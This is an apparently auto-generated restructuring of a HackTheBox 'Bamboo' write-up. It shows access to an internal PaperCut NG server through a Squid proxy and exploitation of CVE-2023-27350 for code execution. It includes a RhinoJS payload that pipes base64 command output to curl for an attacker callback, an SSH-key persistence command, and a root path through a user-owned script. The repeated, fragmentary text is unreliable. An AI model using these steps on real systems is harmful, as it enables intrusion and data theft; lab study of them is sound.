# Bamboo - HackTheBox Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9266A2A786A04A06`
> Repository: hax1ng/machines
> Original path: bamboo/Bamboo_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/bamboo/Bamboo_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

A Squid HTTP proxy on port 3128 lets us reach an internal PaperCut NG 22.0.6 instance. We exploit CVE-2023-27350 (authentication bypass + printer script RCE) to land a shell as papercut. For root, we abuse the fact that server-command is owned by our user but gets executed as root when we trigger a Mobility Print server refresh from the PaperCut Print Deploy admin panel.

## Concept

Reproduce the documented solution for Bamboo - HackTheBox Writeup and recover the flag.

## Objective

Reproduce the documented solution for Bamboo - HackTheBox Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 9/9 snippets parsed; none executed.

## Indicators

- Nmap
- Poking at the Squid Proxy
- Exploitation
- Exploitation (command 2)

## Tools

nmap, curl, python, file

## Phases

### analysis: Nmap

A quick scan reveals two open ports: SSH is standard, nothing interesting there yet. The Squid proxy is the way in.

**Expected:** PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.9p1 Ubuntu
3128/tcp open  http-proxy Squid http proxy 5.9

### analysis: Poking at the Squid Proxy

Squid is an HTTP proxy -- it forwards web requests on your behalf. The interesting thing here is that it might let us access services bound to localhost on the target that we can't reach directly from the outside. After some probing of common internal ports through the proxy, we find PaperCut NG running on 127.0.0.1:9191. PaperCut is a print management application. Visiting the admin panel through the proxy: This loads the PaperCut NG admin login page and reveals the version: 22.0.6 (Build 63825

```bash
curl -x http://{target_ip}:3128 http://127.0.0.1:9191/app
```

**Expected:** reveals the version: 22.

### exploitation: Exploitation

All of our traffic goes through the Squid proxy since PaperCut only listens on localhost. Here's the exploit (rce.py) in action: The RhinoJS payload runs a command and exfiltrates the output via an HTTP callback: We spin up a local HTTP server to catch the base64-encoded output, then run: We're running as papercut.

```python
PROXY = {"http": "http://{target_ip}:3128"}
TARGET = "http://127.0.0.1:9191"
```

**Expected:** output via an HTTP callback: We spin up a local HTTP server to catch the base64-encoded output, then run: We're running as papercut.

### exploitation: Exploitation (command 2)

All of our traffic goes through the Squid proxy since PaperCut only listens on localhost. Here's the exploit (rce.py) in action: The RhinoJS payload runs a command and exfiltrates the output via an HTTP callback: We spin up a local HTTP server to catch the base64-encoded output, then run: We're running as papercut.

```javascript
var runtime = java.lang.Runtime.getRuntime();
var proc = runtime.exec(["/bin/bash", "-c",
    " 2>&1 | base64 -w0 | xargs -I{} curl http://:8888/data/{}"]);
proc.waitFor();
```

**Expected:** output via an HTTP callback: We spin up a local HTTP server to catch the base64-encoded output, then run: We're running as papercut.

### exploitation: Exploitation (command 3)

All of our traffic goes through the Squid proxy since PaperCut only listens on localhost. Here's the exploit (rce.py) in action: The RhinoJS payload runs a command and exfiltrates the output via an HTTP callback: We spin up a local HTTP server to catch the base64-encoded output, then run: We're running as papercut.

```bash
python3 rce.py "id"
# uid=1001(papercut) gid=1001(papercut) groups=1001(papercut)
```

**Expected:** output via an HTTP callback: We spin up a local HTTP server to catch the base64-encoded output, then run: We're running as papercut.

### exploitation: Getting a Proper Shell

Rather than dealing with the clunky callback-based RCE for every command, we inject an SSH key for persistent access: Now we can SSH in directly:

```bash
python3 rce.py "mkdir -p ~/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA...' >> ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys"
```

### exploitation: Getting a Proper Shell (command 2)

Rather than dealing with the clunky callback-based RCE for every command, we inject an SSH key for persistent access: Now we can SSH in directly:

```bash
ssh -i /tmp/bamboo_key papercut@{target_ip}
```

### flag_recovery: User Flag

Perform the documented User Flag step.

```bash
papercut@bamboo:~$ cat ~/user.txt
```

### analysis: Looking Around

Once on the box as papercut, the first thing to notice is what's running as root: Two PaperCut-related processes stand out running as root: These are the PaperCut Print Deploy service and its server component. They run as root (the systemd service has no User= directive) but the binaries live inside /home/papercut/ -- which we own. The systemd service file confirms this:

```bash
ps aux | grep root
```

### analysis: Looking Around (command 2)

Once on the box as papercut, the first thing to notice is what's running as root: Two PaperCut-related processes stand out running as root: These are the PaperCut Print Deploy service and its server component. They run as root (the systemd service has no User= directive) but the binaries live inside /home/papercut/ -- which we own. The systemd service file confirms this:

Documented artifact:
root  502  /home/papercut/providers/print-deploy/linux-x64/pc-print-deploy
root  560  v2023-02-14-1341/pc-print-deploy-server -dataDir=...

### analysis: Looking Around (command 3)

Once on the box as papercut, the first thing to notice is what's running as root: Two PaperCut-related processes stand out running as root: These are the PaperCut Print Deploy service and its server component. They run as root (the systemd service has no User= directive) but the binaries live inside /home/papercut/ -- which we own. The systemd service file confirms this:

```bash
# /etc/systemd/system/pc-print-deploy.service
[Service]
ExecStart=/home/papercut/providers/print-deploy/linux-x64/pc-print-deploy
Restart=always
RestartSec=120
```

### analysis: The server-command Vector

There's another interesting file: server-command is a shell script wrapper owned by papercut. It sources some environment variables and launches a Java class. The key insight: this script gets executed as root when certain PaperCut admin actions are triggered -- specifically, operations from the Print Deploy admin panel.

```bash
ls -la ~/server/bin/linux-x64/server-command
-rwxr-xr-x 1 papercut papercut 456 ... server-command
```

## Source

- Repository: `hax1ng/machines`
- Path: `bamboo/Bamboo_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/bamboo/Bamboo_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
